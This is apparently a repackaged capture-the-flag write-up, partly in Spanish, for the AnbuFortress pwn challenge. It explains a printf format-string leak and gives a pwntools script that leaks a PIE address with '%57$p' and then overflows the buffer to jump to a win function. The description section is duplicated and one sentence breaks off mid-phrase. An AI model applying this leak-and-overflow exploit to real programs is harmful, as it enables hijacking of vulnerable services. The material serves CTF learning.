# AnbuFortress

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-50DBDF7114F9A5AE`
> Repository: CaliphalHounds/nnctf2025_writeups
> Original path: pwn/AnbuFortress/solver/writeup.md
> Source: https://github.com/CaliphalHounds/nnctf2025_writeups/blob/6f2fa1b03ad0ec1435a360f9c5004e0ca3cab692/pwn/AnbuFortress/solver/writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Unknown
**Difficulty:** 

## Description

Debido a los múltiples ataques que hemos recibido el Hokage ha decidido crear nuestro propio sistema de comunicaciones encriptado. No olvide mandarnos su identificador para tenerle en cuenta y no crea que le daremos la clave fácilmente.

## Concept

Debido a los múltiples ataques que hemos recibido el Hokage ha decidido crear nuestro propio sistema de comunicaciones encriptado. No olvide mandarnos su identificador para tenerle en cuenta y no crea que le daremos la clave fácilmente.

## Objective

Reproduce the documented solution for AnbuFortress and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Archivos
- Resolución

## Tools

python, pwntools, gdb, ghidra

## Phases

### analysis: Archivos

Anbu_Fortress

**Expected:** Binario ELF

### exploitation: Resolución

Al analizar el binario en Ghidra observamos que, tras mostrar el banner, main invoca una función info_leak vulnerable a format string. El problema radica en un printf (línea 15) donde se imprime el buffer directamente, sin especificar una cadena de formato. Esta omisión permite al atacante suministrar especificadores como %p, %lx, etc., provocando filtraciones del stack en tiempo de ejecución y exponiendo direcciones o datos internos del proceso (direcciones de funciones), información que puede

```python
from pwn import *
import re

binary = "./Anbu_Fortress"
padding = 88
main_offset = 0x1752   
ret = 0x0000000000001016

p = process(binary)
gdb.attach(p, gdbscript=f'''
b *main
c
''')

main = 0x555555555752
win = 0x555555555209
offset = win - main
print(f"Este es el offset {hex(offset)}")

p.sendlineafter(b"Introduzca su identificador: ", b"%57$p")

output  = p.recvuntil(b"ero", timeout=2).decode(errors="ignore")
output += p.recvline(timeout=2).decode(errors="ignore")
print(f"[DEBUG] Output recibido:\n{output}")

pie_base = 0

m = re.search(r"0x[0-9a-fA-F]+", output)
if m:
    leak = int(m.group(0), 16)
    print(f"[+] Leak guardado: {hex(leak)}")

    pie_base = leak - main_offset
    print(f"[+] Base del PIE: {hex(pie_base)}")

    win_addr = leak + offset
    print(f"[+] Dirección win: {hex(win_addr)}")
else:
    print("[-] No se encontró leak")
    win_addr = 0

new_ret = pie_base + ret
print(f"Este es el nuevo ret_ {hex(new_ret)}")

payload = b"A" * padding + p64(new_ret) +  p64(win_addr)

print(f"[DEBUG] Payload length: {len(payload)}")

p.sendline(payload)

p.interactive()
```

## Source

- Repository: `CaliphalHounds/nnctf2025_writeups`
- Path: `pwn/AnbuFortress/solver/writeup.md`
- Commit: `6f2fa1b03ad0ec1435a360f9c5004e0ca3cab692`
- URL: https://github.com/CaliphalHounds/nnctf2025_writeups/blob/6f2fa1b03ad0ec1435a360f9c5004e0ca3cab692/pwn/AnbuFortress/solver/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
